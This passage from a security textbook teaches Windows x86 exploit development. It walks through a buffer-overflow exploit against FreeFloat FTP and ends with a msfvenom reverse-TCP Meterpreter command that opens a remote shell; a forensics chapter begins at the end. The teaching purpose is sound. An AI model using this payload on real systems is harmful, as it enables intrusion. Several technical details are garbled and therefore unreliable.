The Thread Environment Block (TEB) is a memory structure located in the user-mode address space, which is unique to each thread and stores useful information about the thread, but it has the highest knowledge in kernel mode:

![](images/Figure_10.6.png)

Figure 10.6: Windbg – TEB example of a process

The first thread is the primary thread, and another thread has its TEB. Since some process has more than one thread, each thread has its own information like (local storage, exception handler’s, and so on).

Every TEB shares the memory allocations of the process that starts them. But TEB can execute instructions that complete tasks efficiently. Since the environment is located in the no kernel block of the memory, it requires writeable access.

[Stack and heap](#contents.xhtml_sc3_266a)

The stack is a special short-term local storage in memory that is used to store temporary variables created by each function, including the main() function. The variables are stored in an ordered manner.

Every time a function or a thread declares a new variable, that variable is pushed onto the stack once the function finished the operation, all variables that are pushed onto the stack is freed or the stack is destroyed and that region of memory becomes ready for other stack variables. So, we can say the stack is last in, first out (LIFO).

When we compile software, the compiler enters through the main function, and a stack frame is created, which holds the data for one function call like the return address, parameters, and the function local variables. All this information is stored in one frame. So, we can say that a process has multiple threads, and every thread is allocated its stack frame. Let us take an example:

![](images/Figure_10.7.png)

Figure 10.7: Simple (C) code for simple addition between two variables

As we can see in [Figure 10.7](#ch10.xhtml_fig10-7), we have the main function and three variables (z and y and sum). Once we run the program, a stack frame is created holding the main function and the three variables are only accessible in the memory until we execute the printf() function, once we execute return 0, the stack frame is no longer accessible. If we have another function in the preceding code to calculate other variables then another stack frame will be created.

As we mentioned before, the stack is LIFO, which means the last data you put into the stack is the first data you remove from the stack. The stack is like an array data structure, as the data can be stored and removed from a location named top of the stack.

There are two instructions that manage the stack operations from the assembly language, which are PUSH and POP. PUSH is when you push data into the top of the stack and in POP you remove data from the top of the stack. To understand more, let us look at the following diagram:

![](images/Figure_10.8.png)

Figure 10.8: Windows Stack Growth

As we can see in [Figure 10.8](#ch10.xhtml_fig10-8), the stack builds the data from the bottom of the stack to the top of the stack. The stack grows in a reverse direction, from high memory address to low memory address. Also, we see the PUSH instruction that pushes the data towards the top of the stack.

We have the stack pointer (SP) or ESP register which is a small register that points to the last item we put onto the stack which holds the memory address of the current item at the top of the stack.

In full-stack convention, the SP or ESP register will be decreased when the item is pushed onto the stack, and the opposite is when we pop an item off the stack, the SP register is increased. Let us see a practical example:

![](images/Figure_10.9.png)

Figure 10.9: Simple addition program in C

Let us take the C program that we saw in [Figure 10.8](#ch10.xhtml_fig10-8), which is a simple addition between two arguments and let us see how this program runs in the stack:

![](images/Figure_10.10.png)

Figure 10.10: C program loaded in the stack

As we can see in [Figure 10.10](#ch10.xhtml_fig10-10), we have loaded the C program in the stack and it loads the arguments from right to left order. And then a return address will be pushed after the function arguments, and as we can see ESP points to the top of the stack. Let us also see if we pushed another data on how it will look in the stack:

![](images/Figure_10.11.png)

Figure 10.11: C program loaded in the stack – part 2

As we can see in [Figure 10.11](#ch10.xhtml_fig10-11), the C program is loaded in the stack but since we pushed ECX as a new value, the EBP becomes an old base pointer since the ESP has moved to a new location. Let us analyze an assembly code on a debugger to understand more:

![](images/Figure_10.12.png)

Figure 10.12: Assembly code

As we can see in [Figure 10.12](#ch10.xhtml_fig10-12), we have written a simple assembly code using the C runtime library for win32 to produce a message (Python is the one). section .data allows us to inline data like variables, buffer size, and file name in the program that we can reference in the code by name.

We also created a variable called Message and we put another value which is 10 or 0x0A in hex. In line 5, the format indicates a string, which is Python. Assembly has another section which is called section .bs that declares variables.

We have section .text which has the actual code of our program, as we can see that we have pushed the ebp instruction and have mov  ebp, esp which means that we assign the value of esp to epb and then push ecx, message, format then call printf.

This code is written in the code block program for the Windows environment, and you can choose your favorite text editor. So, our code will be saved as .asm and we need to convert it to obj. We can do that using NASM, which is an assembler for Intel x86\. We can type the following command:

nasm.exe –f win32 name.asm)

Then we will use gcc to convert the .obj to the executable which is already installed with the code block program by typing the following command:

gcc.exe name.obj –o name2.exe

Since we have our executable now, let us examine it from the debugger and we will use an immunity debugger and we can download it from the following link [https://www.immunityinc.com/products/debugger/index.html](https://www.immunityinc.com/products/debugger/index.html).

Once we install an immunity debugger, we open it as administrator, and then we can open our executable file:

![](images/Figure_10.13.png)

Figure 10.13: Immunity Run trace

As we can see in [Figure 10.13](#ch10.xhtml_fig10-13), once our executable loads in our debugger we click right on the starting point and choose Run trace | Add entries of all procedures so we can trace instructions. We will understand how immunity works later in this chapter:

![](images/Figure_10.14.png)

Figure 10.14: Immunity mov ebp, esp

As we can see in [Figure 10.14](#ch10.xhtml_fig10-14), our program code is in the debugger and used MOV EBP, ESP which means to assign the value of ESP to EBP. After we execute our instruction using f8, we see both EBP and ESP have the same value which is 002FF28\. We can see the same value 002FF28 at the top of the stack at the right down the window:

![](images/Figure_10.15.png)

Figure 10.15: Immunity executing our message

As we can see in [Figure 10.15](#ch10.xhtml_fig10-15), we executed or PUSH our message to the stack and then PUSH the format. After we PUSH the first data message address 0022FF20 to the top of the stack and we PSUH format data address 0022FF1C.

We notice that how the top of the stack is decreased (4 bytes > the number of dowrds) from 0022FF20 to 0022FF1C since we are using x86, and in case we POP we increased 4 bytes, and that shows how the stack move upwards to lower addresses as items are pushed to it.

[Heap](#contents.xhtml_sc4_267a)

Heap is the segment where usually the dynamic memory is allocated which is used to store arrays, global variables, and created classes. Heap is the opposite of stack, it must be managed by the program or application and not highly managed by the CPU. Heap is larger and free-floating and the memory size is dynamically allocated at run-time, in other words, there is no limit on memory size, which is why it has slower access than the stack.

To be able to allocate memory on the heap, we must use malloc(), calloc() which are C functions, once we use this function to allocate memory heap, we must use free(). So, to free the memory, otherwise, we will have a memory leak:

![](images/Figure_10.16.png)

Figure 10.16: Windows Heap

As we can see in [Figure 10.16](#ch10.xhtml_fig10-16), the heap is opposite of the stack as it grows from low memory address to high memory address.

[Portable executable and dynamic-link libraries](#contents.xhtml_sc3_268a)

One of the most important sections we need to understand is the building block, which will handle our injection and turn it into a shell. That will come through our deep knowledge of DLL and PE format.

Program image portion is where the actual executable resides in the memory. The PE is the format of the executable, which holds the executable and DLL’s. The program image has the following sections:

*   .text section: It holds the executable code or executable instructions.
*   rdata section: It holds read-only data, like literal strings, constants, and debug directory information.
*   .data and .bss section: It holds the program global data. This section is readable, writeable and the size of this section is determined at execution.
*   .rsrc section: This holds the non-executable parts such as images, icons, and strings:

![](images/Figure_10.17.png)

Figure 10.17: Immunity PE header

As we can see in [Figure 10.17](#ch10.xhtml_fig10-17), we can view the PE header for our previous assembly code in the immunity debugger by using ALT + M.

[Dynamic-link libraries](#contents.xhtml_sc4_269a)

DDLs or executable modules or the Microsoft shared library occupy a portion of the memory space. They are the same as executables, but we cannot call them directly. Instead, they are called by the executable.

Why use DLL? Because many systems core DLL’s will have the same referenced locations in memory. So, programs or applications need callable instructions, and many DLLs are located in the same regions in memory. In exploit development, we use DLLs to find an instruction that we put on the same location so we can reference it. Also, DLLs are useful when we need our exploit which works in different operating systems, and that requires the program to use native DLLs. In other words, we use DLLs instruction to jump to our shell.

For example, in some cases, to be able to overwrite EIP instauration we need to jump to ESP to execute shellcode, as jump ESP is common in Windows programs, and since Win programs use some DLLs that have instruction to jump to ESP and has a static address in memory, we can use that instruction in the DLLs to jump to ESP to overwrite EIP:

![](images/Figure_10.18.png)

Figure 10.18: Immunity executable modules

As we can see in [Figure 10.18](#ch10.xhtml_fig10-18), we can view the executable modules for our previous assembly code in Immunity Debugger by using Alt + E. Also, OS DLLs like ntdll and user32, and so on, are being used in overflow exploits.

[Big and little endian](#contents.xhtml_sc2_270a)

Big and little endian refers to the formats of byte arrangement. The data in memory is represented in hexadecimal 0 - F and each value represents 0 – 15\. For example, 0 in hexadecimal is 0000 in binary and F is 1111 in binary. Hexadecimal makes it easier when we read and write memory. In 32-bit memory, we have 32 positions for specific bits, and every hexadecimal value represents 4 bits, and the equivalent can be 8 hexadecimal characters (0x012345678).

The Intel/AMD uses little endian for the memory addressing; that means the least significant bytes are stored in the smallest memory address before the significant bytes. The big endian means that the most significant bytes are stored in the smallest memory address before the less significant bytes. In other words, big endian moves from left to right and little endian moves from right to left.

Remember: We have 32 bits in a word. We have 8 bits in a byte. We have 4 bytes in a word. The address of the 4-byte word is the address of the first byte. To understand better, let us look at the following diagram:

![](images/Figure_10.19.png)

Figure 10.19: Byte arrangement – little and big endian

As we can see in [Figure 10.19](#ch10.xhtml_fig10-19), the little-endian starts from the least significant byte -> right to left, and the big-endian starts from the most significant byte -> left to right. That is the case if we have a byte. However, if we have an 8 byte like 0x12345678, 0x9abcdef0, in the memory it will be stored like the following:

0x00: 78 56 34 12

0x04: f0 de bc 9a

In Python, we can use the sys module to test the system if it is little or big endian:

![](images/Figure_10.20.png)

Figure 10.20: Python system check – little and big endian

As we can see in [Figure 10.20](#ch10.xhtml_fig10-20), we used the sys module with sys.byteorder which is an indicator of the native byte order, which has the value big or little.

Also, we can use Python to convert the Python string to little or big endian bytes using the struct module:

![](images/Figure_10.21.png)

Figure 10.21: Python convert string to little or big endian

As we can see in [Figure 10.21](#ch10.xhtml_fig10-21), we imported the struct module, and we used struct.pack, which packs according to the format string format, >I is a format string for big endian and <I is the opposite for little endian. The struct.calcsize is used to give us the size of the struct:

![](images/Figure_10.22.png)

Figure 10.22: Python convert string to little or big endian: Result

As we can see in [Figure 10.22](#ch10.xhtml_fig10-22), it gives us the conversation to the little and big endian and gives us the size which is 4 bytes.

[Playing with the stack](#contents.xhtml_sc2_271a)

The concept behind writing exploits is to inject data into an area of the memory. In this area, there is no bound checking. So, when we copy more data into a variable more than what was expected and with no bound checking, it will place our data into the stack and overwrite saved values, and one of the important values is the EIP.

Why EIP? Exploitation is to make the application or the software do something that it has not been designed to do, such as running your shell. The easy way to do that is to control the application execution flow and redirect to run your shell and that occurs by controlling the EIP, the instruction pointer which a register points to the next instruction to be executed. The following figure will show how injected data can be pushed into the stack and overwrite saved register values like EIP:

![](images/Figure_10.23.png)

Figure 10.23: Overwriting EIP through data injection fuzzing

As we can see in [Figure 10.23](#ch10.xhtml_fig10-23), we have flooded the stack with different characters to know which area we need to overwrite. So, we have used As, Bs and Cs characters, so those characters will tell us where we have landed in the stack. The idea behind using different characters is to know the size of the test of our characters needed. As seen in [Figure 10.23](#ch10.xhtml_fig10-23), we have located the EIP register, so we are going to generate unique characters that combine the size of As, Bs, and Cs, so it will inject into the vulnerable software and overwrite the EIP.

The next step is to determine how much data we need to push onto the stack to reach the EIP register and overwrite it. In many cases, as we mentioned before in the DLLs section, we can locate an instruction to reference in the EIP such as jump to ESP as the available space are located there, which will help us to know how much data we need to push in that space as our shellcode will be located in that small part of the space. We will understand more in the practical part, but before that, let us understand the immunity debugger first.

[Debugger tools](#contents.xhtml_sc2_272a)

Debugger tools are essential for software development, reverse engineering, and security analysis. They allow developers and analysts to examine the internal workings of a program, understand its behavior, and identify any issues or vulnerabilities. Here is a brief explanation of some widely used debugger tools:

*   x32dbg/x64dbg
    *   Platforms: Windows
    *   x32dbg and x64dbg are open-source debuggers for 32-bit and 64-bit Windows applications, respectively. They provide a user-friendly graphical interface and are equipped with powerful features for dynamic analysis, including disassembly, stepping through code, setting breakpoints, and examining registers and memory. They are particularly favored in reverse engineering and malware analysis communities.
*   OllyDbg
    *   Platforms: Windows (32-bit)
    *   OllyDbg is a 32-bit assembler-level analyzing debugger for Microsoft Windows applications. It emphasizes binary code analysis, making it particularly useful for finding and exploiting software vulnerabilities. OllyDbg is known for its intuitive user interface and a wide array of plugins that extend its functionality, although it lacks official support for 64-bit binaries.
*   Immunity Debugger
    *   Platforms: Windows
    *   Immunity Debugger is a powerful tool combining a debugger with a Python scripting engine. It is designed for vulnerability analysis and development of exploits, offering deep insights into the execution of binaries. It integrates seamlessly with other tools in the Immunity Suite, catering especially to security professionals working in penetration testing and exploit development.
*   GDB (GNU Debugger)
    *   Platforms: Multiple, including Unix-like systems
    *   GDB is the GNU Project’s Debugger that allows you to see what is going on inside another program while it executes or what it was doing at the moment it crashed. GDB works with both compiled languages like C, C++, and Fortran, and scripting languages like Python. It supports a variety of architectures and is extendable with scripts for automated debugging and analysis.
*   Python Exploit Development Assistance for GDB (PEDA)
    *   Platforms: Compatible with GDB on Unix-like systems
    *   PEDA is an extension for GDB that enhances its functionality, specifically tailored for exploit development and reverse engineering. It provides a more user-friendly interface to GDB, adding colorful output and simplifying the process of analysis and debugging. Features include automated exploit pattern generation, memory visualization, and opcode analysis, making GDB more accessible and powerful for exploit developers.

Each of these debuggers serves specific needs and platforms, with x32dbg/x64dbg and OllyDbg being favorites on Windows for binary analysis, Immunity Debugger standing out for exploit development, and GDB (along with PEDA) being essential tools for a wide range of debugging tasks on Unix-like systems.

[Immunity Debugger](#contents.xhtml_sc2_273a)

Immunity Debugger is a great and powerful debugger tool and allows us to use Python scripts to automate many processes. Immunity Debugger is used to write exploits, malware analysis, and reverse engineering. It has a friendly graphical interface along with a command line. Refer to the following figure:

![](images/Figure_10.24.png)

Figure 10.24: Immunity debugger

In the immunity debugger interface, we have four windows, as we see in [Figure 10.24](#ch10.xhtml_fig10-24), which are the following:

*   CPU instructions or disassembly: It displays the memory address, assembly instructions, instruction operation code (opcode), current execution point, comments, and the names of the functions.
*   Register: It displays the general-purpose registers, instruction pointer (IP), and flags which are with the state of the running program.
*   Stack: It displays the current state of the stack and displays the ESP (stack pointer register) and shows the data located at the address in the stack.
*   Dump: This displays the content of the application’s memory and shows in the hex view format.

[Fuzzing](#contents.xhtml_sc2_274a)

Fuzzing is an automated process to find software bugs or vulnerabilities. It works by sending random injected data to the different functionalities of software until one bug pops up. Usually, the bug appears if the software crashes, then the attacker will analyze where this crash happened or the injected data hits the functionality that makes the software crash. For example, when software expects the user to submit a password that consists of 8 characters, but the user submits 20 or 255 characters, with no size checking, it will cause the software to crash, and so it may lead to exploitable buffer overflows or DDoS. Fuzzing works towards applications, software, protocols, and so on. We will learn how to create a fuzzing script using Python, later in this chapter.

[Basic buffer overflow](#contents.xhtml_sc2_275a)

Buffer overflow is a section of memory allocated that contains anything from character strings to an array of integers that are used by programs. The buffer overflow occurs when the software/application puts more data in a buffer than it can handle, which causes the data to overflow into the storage. Buffer overflow vulnerability can cause risks like program or system crashes and remote/local code execution. Let us take an example:

![](images/Figure_10.25.png)

Figure 10.25: Simple C vulnerable program – buffer overflow

As we can see in [Figure 10.25](#ch10.xhtml_fig10-25), we have a simple C code that accepts a password of 20 characters and then we print the password. We can compile the .C in Linux using GCC by the following command:

gcc buffer.c –o buffer)

![](images/Figure_10.26.png)

Figure 10.26: Simple C vulnerable program – buffer overflow – part 2

As we can see in [Figure 10.26](#ch10.xhtml_fig10-26), we have compiled the C program and entered less than 20 characters, and the program prints our input, and the program exits normally. When we enter more than 20 characters, it shows us stack smashing detected, which is a term that refers to a bug in the code that can cause a buffer overflow and a flag used by gcc to check buffer overflow, but we can deactivate that flag by using:

-fno-stack-protector

![](images/Figure_10.27.png)

Figure 10.27: Simple C vulnerable program – buffer overflow – part 3

In [Figure 10.27](#ch10.xhtml_fig10-27), we have complied the C program using -fno-stack-protector flag and when we entered more than 20 characters it gives us a segmentation fault.

Let take another example with a simple C code and analyze the buffer overflow with GDB assembly before we exploit the vulnerable software:

![](images/Figure_10.28.png)

Figure 10.28: C vulnerable program – buffer overflow – part 1

We have a simple C code in [Figure 10.28](#ch10.xhtml_fig10-28), and as we can see the first entry point of the program is main() which is the calling func function that has the parameter .argv[1]. Then we have the return address which is return 0; will be pushed on the stack after the function exits.

We have also the buffer size which is 50 with the strcpy function which will copy the parameter into the buffer. We know that EBP is used to refer to the local variables and parameters, so the stack will have the buffer size 50, the return address, and the EBP. Let us compile the program and exam it through the GDB assembly:

![](images/Figure_10.29.png)

Figure 10.29: C vulnerable program – buffer overflow – part 2

As we can see in [Figure 10.29](#ch10.xhtml_fig10-29), we have compiled the program using C and run it inside GDB. We put more characters in more than 50 buffer sizes which gives us a segmentation fault because our return address was overwritten:

![](images/Figure_10.30.png)

Figure 10.30: C vulnerable program – buffer overflow – part 3

As we can see in [Figure 10.30](#ch10.xhtml_fig10-30), we have looked at the registers by using the info registers command and we can see that the EIP, EBX, and EBP registers were overwritten with the 0x41414141 address. To be able to exploit that program, we need to change the return address to somewhere else like our shellcode. Let us do that through a known vulnerable program.

[Writing a buffer overflow exploit](#contents.xhtml_sc3_276a)

Before we start to exploit the free float FTP server, which is a vulnerable and old FTP server, we need to understand the first step in exploitation development. It is to understand the program/application very well and its functionalities. So, we can find any weaknesses or bugs.

Note: To set up our lab we need to install the following requirements: Windows XP VM, Notepad++ or any editor of your choice, we need to install Immunity Debugger or Ollydbg Debugger from here [http://debugger.immunityinc.com/](http://debugger.immunityinc.com/) and [http://ollydbg.de/download.htm](http://ollydbg.de/download.htm) we need to install Mona.py from here [https://github.com/corelan/mona](https://github.com/corelan/mona) and, finally we need to install the free float FTP server from here [https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip](https://www.exploit-db.com/apps/687ef6f72dcbbf5b2506e80a375377fa-freefloatftpserver.zip).

In our example with FreeFloat the FTP server is installed in our Windows XP virtual machine. We know how the commands look like that is being sent from the client to the server through Wireshark:

![](images/Figure_10.31.png)

Figure 10.31: Wireshark – FreeFloat FTP server commands

As we can see in [Figure 10.31](#ch10.xhtml_fig10-31), we know that the commands between the client and the server USER – PASS – SYST – LIST and based on the server response we can write the right fuzzing script for the target program those commands. However, those are not the full commands between the client and the server. In our example here, we are going to target the REST command which is responsible for file transfer that is to be restarted:

![](images/Figure_10.32.png)

Figure 10.32: Fuzzing script for Freefloat FTP

As we can see in [Figure 10.32](#ch10.xhtml_fig10-32), we imported the socket module and sys. We take the target IP and the target port then we submit the user and pass value and once we authenticated to the server. It will send the REST command with A * 1000 which the program will receive and so it will crash:

![](images/Figure_10.33.png)

Figure 10.33: Freefloat FTP - crash

As we can see in [Figure 10.33](#ch10.xhtml_fig10-33), the Freefloat FTP server has crashed because it received data more than it can handle, which may indicate buffer overflow vulnerability. So, let us repeat the crash but inside our Immunity Debugger:

![](images/Figure_10.34.png)

Figure 10.34: Freefloat FTP – crash inside immunity

As we can see in [Figure 10.34](#ch10.xhtml_fig10-34), we have re-run our script and repeated the crash inside the Immunity Debugger. We see that the EIP register was overwritten 41414141 which is the HEX value of letter A which we sent by our script and the program crashed because EIP is an invalid memory address.

The next is to install mona.py which is pycommand for immunity debugger that can be used for address search, egg hunter generation, pattern generation, comparison, and so on. We can install mona.py in (C:\Program Files\Immunity Inc\Immunity Debugger\PyCommands) or we can change the directory and configure immunity to locate mona.py in the new folder by running this command in immunity down bar (!mona config -set workingfolder c:\newfolder\%p):

To be able to exploit the free float FTP server, we need the following steps:

1.  We need to find the offset on the buffer to our four bytes that will overwrite the EIP.
2.  We need to find a free space for our shellcode.
3.  We need to use (Jump ESP) to jump to our shellcode in memory.
4.  Finally, we need to build our payload.

[The offset of the EIP](#contents.xhtml_sc3_277a)

The first step is to find the offset in the buffer to overwrite the EIP. This will allow us to control the execution flow. We can achieve that by using the pattern create in mona.py. This feature will allow us to create a cyclic pattern in which every 3 characters is unique. It will allow us to know the four bytes of the pattern in the EIP when the application crashes. We can use this command in the immunity down bar (!mona pc 1000):

![](images/Figure_10.35.png)

Figure 10.35: Pattern create in mona.py

As we can see in [Figure 10.35](#ch10.xhtml_fig10-35), the pattern was created. For example, Aa0Aa1Aa2Aa3Aa4A… and it will be saved in a log file. We can replace the A x 1000 in our script with this pattern:

![](images/Figure_10.36.png)

Figure 10.36: Fuzzing script with our pattern

The next step is to re-open the free float in immunity and execute our script, as shown:

![](images/Figure_10.37.png)

Figure 10.37: Our generated pattern in immunity

As we can see in [Figure 10.37](#ch10.xhtml_fig10-37), the program crash and Immunity Debugger the EIP has overwritten with the unique 4 bytes pattern. The crash value is 32694131\. This value will be somewhere in the pattern we generated before. The next step is to know the offset by search in the pattern how many bytes that lead to our value. We can achieve this by using the findmsp command which will show us the EIP offset. Execute this command in immunity down bar (!mona findmsp):

![](images/Figure_10.38.png)

Figure 10.38: !mona findmasp in immunity

As we can see in [Figure 10.38](#ch10.xhtml_fig10-38), our EIP offset is 245 bytes. The following four bytes after this offset will overwrite the EIP. Also, findmasp will be saved in a log file in the immunity installed folder.

[Free-space for our shellcode](#contents.xhtml_sc3_278a)

Since we control the execution flow, the next step is to find a space to put our shellcode which will give us the actual interactive shell to the system. If we view our findmsp log file will find that there are 742 bytes free space in ESP and we notice that ESP is close to EIP. We need to subtract EIP Offset 245 from ESP value 258\. We have only 11 bytes, and since we will write 4 bytes into the EIP, we will subtract 4 from 11\. Then, we will have 7 bytes. So, ESP offset is 7 bytes behind EIP.

We need to apply these calculations because that will help us build our exploit and overwrite the EIP with the memory address of JMP ESP and write our shellcode in the ESP. To achieve that, we need to get the memory address of our CPU instruction that makes the jump to ESP. We can do that by running the following command in the immunity down bar (!mona jmp -r ESP):

![](images/Figure_10.39.png)

Figure 10.39: !mona findmasp in immunity

As we can see in [Figure 10.39](#ch10.xhtml_fig10-39), we have found many JMP ESP instructions that are inside the DLLs loaded in memory at execution time and process binary. All we need is to choose the JMP ESP instructions that do not support the ASLR protection. We will know about ASLR later in the chapter. So, simply, we need to overwrite EIP with the address on one of these instructions, which will make a jump to our payload.

[Removing bad characters](#contents.xhtml_sc2_279a)

The next step is to remove bad characters, most probably our shellcode will have bad characters and our JMP ESP instructions may contain those bad characters. Removing bad characters can break our shellcode so we need to find and remove them. The following are the most common bad characters:

| 00 | (NULL) |
| 0A | (Line Feed \n) |
| FF | (Form Feed \f) |
| 0D | (Carriage Return \r) |

Table 10.1: Bad characters

The process will start by creating possible characters in HEX 0x00 till 0xff and put them in our script, and then we launch the script, after the program crash, we will see if the array has changed. So, if it is a bad character, then we remove that bad character. We can use mona.py to create that array by using the following command (!mona bytearray):

![](images/Figure_10.40.png)

Figure 10.40: !mona byte array in immunity

As we can see in [Figure 10.40](#ch10.xhtml_fig10-40), the byte array has been created and we can use it in our script and launch the script against the Freefloat. When the program crashes, it runs the following command in immunity 0x00BFFC2C which will make mona.py compare that address (ESP address) with the byte array file. Note: This address is for Windows XP:

![](images/Figure_10.41.png)

Figure 10.41: !mona byte array in immunity

As we can see in [Figure 10.41](#ch10.xhtml_fig10-41), it shows us 00 NULL bytes as a bad character which corrupts the first byte so we can re-generate the array by removing the bad character by typing the following command (!mona bytearray -cpb \x00):

![](images/Figure_10.42.png)

Figure 10.42: !mona remove bad character in immunity

As we can see in [Figure 10.42](#ch10.xhtml_fig10-42), the byte array has been re-generated without the bad character (x00). So you can repeat that process again (!mona compare -f bytearray.bin -a 0x00BFFC2C) and then again remove the next bad character (!mona bytearray -cpb \x00\x0a) and so on.

[Building our exploit](#contents.xhtml_sc2_280a)

Since we have removed all bad characters, now let us build our payload. We are going to replace the byte array in our script with a test shellcode as the following figure:

![](images/Figure_10.43.png)

Figure 10.43: Exploit script with a test shellcode

As we can see in [Figure 10.43](#ch10.xhtml_fig10-43), in line 10, we have put \xcc as a test shellcode which is an opcode for a breakpoint for the EIP to make sure our exploit is working fine. In line 16, we have put byte array 7 bytes behind our EIP by adding 7 Cs so the ESP will point directly to our byte array after the program crashes. In line 18, we added Ds for the remaining buffer length.

In line 13, we have chosen the JMP ESP instruction to overwrite EIP and we have chosen the USER32 DLL address 7e429353 and we have written it in little endian (\x53\x93\x42\x7e) since we are dealing with x86 architecture. Let us re-open the free float on the immunity debugger and execute our script:

![](images/Figure_10.44.png)

Figure 10.44: Exploit script in Immunity Debugger

As we can see in [Figure 10.44](#ch10.xhtml_fig10-44), we have executed our script but this time the program did not crash. Instead, it hit one of our breakpoints and paused the debugger, which indicates our control of the execution flow.

The last step is to create a payload using msfvenom with escaping the bad characters using the following command and steps:

1.  Create the payload: (sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT<4444> -e x86/shikata_ga_nai -b "\x00\x0a\x0d" -f –c).
2.  Replace the test shellcode in our script with the msfvenom shellcode.
3.  Start Metasploit handler (use exploit/multi/handler).
4.  Reopen the free float FTP and execute the exploit script – YOU GOT A SHELL.

[Exploit development protections](#contents.xhtml_sc2_281a)

Exploitation development is not as easy as we see in the free float FTP server. Nowadays, we have a lot of protection mechanisms that makes discovering the buffer overflow a hard task.

One of these protections is Execution Prevention (DEP). It is a system-level memory protection DEP that allows the system to mark one or more pages in the memory as non-executable. There is a technique that can bypass DEP, such as overwriting the Structured Exception Handling (SEH) run our shellcode.

Another protection mechanism being implemented in almost all the operating systems is the address space layer randomization (ASLR). ASLR is a guard against buffer overflow and it works by randomizing the location in memory, in other words, it makes the memory addresses of the running processes on systems not predictable. Also, some techniques can bypass ASLR by building the exploit in memory with the components of shared libraries that have consistent memory locations. This technique is called return-oriented programming (ROP).

[Conclusion](#contents.xhtml_sc2_282a)

In this chapter, we started to learn about Intel CPU Architecture (x86) registers such as general-purpose, special-purpose, segment, and EFLAGS registers. Then we moved to Windows memory structure and learned about Kernel, PEB, and TEB.

We also have learned about Portable Executable and DLLs and how DLLs are being used in exploitation development. We have learned about big and little endian, the difference between them, how they are useful in writing exploits, and how to write a Python script to convert them.

We have in-depth information about stack and heap, how the stack flow works, and how we can manipulate the stack. We also learned fuzzing and how to write fuzzing scripts using Python.

The chapter also had a practical on how to use Immunity Debugger, how to write basic buffer flow exploit using Python and how to find a free space for our shellcode moving to remove the bad characters. Finally, we have simple learning on the different exploit development protections.

[Multiple choice questions](#contents.xhtml_sc2_283a)

1.  EAX: Is a base register that has no specific or special purpose. True/false
2.  EDX: It is a data register and is used for complex calculations. True/false
3.  EDI: It is a base pointer that points to the bottom of the stack. True/false
4.  EIP: It points to the memory address of the next instruction to be executed by the CPU. True/false
5.  Segment registers: They are a group of 32-bit registers that are defined in a program containing data, code, and stack. True/false
6.  DF: It indicates that the signed arithmetic operation result is too small or too large to fit into the destination. True/false
7.  In Win32 the address range is from 0x00000000 to 0xFFFFFFFF. True/false
8.  Stack is LIFO (last in, first out). True/false
9.  HEAP is the segment where usually the dynamic memory allocated is used to store arrays and global variables. True/false
10.  rdata section: It holds the executable code or executable instructions. True/false
11.  Big and little endian refers to the formats of byte arrangement. True/false
12.  Technique ROP is used to bypass ASLR. True/false

[Answers](#contents.xhtml_sc3_284a)

1.  False
2.  True
3.  False
4.  True
5.  False
6.  False
7.  True
8.  True
9.  True
10.  False
11.  True
12.  True

[Programming challenge](#contents.xhtml_sc2_285a)

A new software was released (easy RM to MP3 converter) and as an exploit developer, you are required to find a buffer overflow on this software and build your exploit code.

[Further readings](#contents.xhtml_sc2_286a)

*   Exploit development articles: [https://www.corelan.be/index.php/articles/](https://www.corelan.be/index.php/articles/)
*   Assembly tutorials: [https://www.tutorialspoint.com/assembly_programming/index.htm](https://www.tutorialspoint.com/assembly_programming/index.htm)
*   Physical and virtual memory in Windows 10: [https://answers.microsoft.com/en-us/windows/forum/windows_10-performance/physical-and-virtual-memory-in-windows-10/e36fb5bc-9ac8-49af-951c-e7d39b979938?auth=1](https://answers.microsoft.com/en-us/windows/forum/windows_10-performance/physical-and-virtual-memory-in-windows-10/e36fb5bc-9ac8-49af-951c-e7d39b979938?auth=1)

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# [CHAPTER 11Forensics with Python](#contents.xhtml_ch11a)

[Introduction](#contents.xhtml_sc2_287a)

Forensics is an indispensable aspect of both cybersecurity and offensive security, as it plays a crucial role in safeguarding and analyzing digital assets. With technology advancing rapidly and an increasing reliance on internet-enabled devices, cyberattacks have become more prevalent, posing significant threats to individuals, organizations, and governments. In the realm of cybersecurity, digital forensics assists in identifying, collecting, and analyzing evidence of cyberattacks, enabling organizations to comprehend the extent of the breach, pinpoint vulnerabilities, and implement appropriate countermeasures. In the context of offensive security, which entails proactively identifying and exploiting vulnerabilities, forensics is employed to gather intelligence that informs the development of effective attack strategies.

Python, a versatile and powerful programming language, significantly contributes to the effectiveness of digital forensics in both cybersecurity and offensive security. Its readability, wide-ranging libraries, and active community support make Python an ideal choice for developing tools and scripts that automate various tasks in digital forensics. With Python, custom tools can be created for analyzing log files, parsing network packets, or extracting data from different file formats. Moreover, it can be utilized in automating malware reverse engineering, uncovering vulnerabilities in web applications, and conducting password cracking and network traffic analysis. Python’s adaptability and flexibility empower forensic analysts and offensive security professionals to stay ahead of emerging threats, ensuring the robustness and resilience of digital systems.

In this chapter, we will learn how to use Python 3 to create scripts for file analysis and file metadata. We will also learn how to create scripts for analyzing PDF files, which will be useful for identifying malicious PDF files. We will also learn how to filter data in TXT files and search for specific content, how to present that data using data visualization, and finally, how to use Python 3 in network forensics.

[Structure](#contents.xhtml_sc2_288a)

In this chapter, we will discuss the following topics:

*   File analysis
*   File metadata
*   Analyzing PDF files
*   Analyzing TXT files
*   Data visualization
*   Network forensics

[Objectives](#contents.xhtml_sc2_289a)

By the end of this chapter, we will be able to understand what file analysis is and how we can extract different information from different file extensions. From network analysis, we will learn how to capture and dissect network traffic, perform packet analysis, and whip up network-based intrusion detection systems like a master. From memory analysis, we will dive into memory dumps to extract precious intel, detect nasty malware, and investigate memory-based attacks. Finally, we will learn how to perform disk analysis, such as recovering deleted files, analyzing disk images, and investigating file systems for evidence.

[File analysis](#contents.xhtml_sc2_290a)

File analysis is a critical component in the ever-evolving field of cybersecurity, providing valuable insights into the nature and behavior of digital files, which can be instrumental in preventing, detecting, and mitigating cyber threats. As organizations and individuals increasingly rely on digital systems and data, understanding the intricacies of files and their potential risks becomes paramount to maintaining a secure digital environment. By examining files in-depth, cybersecurity professionals can identify potentially malicious files, uncover hidden information, and determine the intent behind unusual file behavior, allowing them to make informed decisions regarding the protection of sensitive data and the integrity of computer systems.

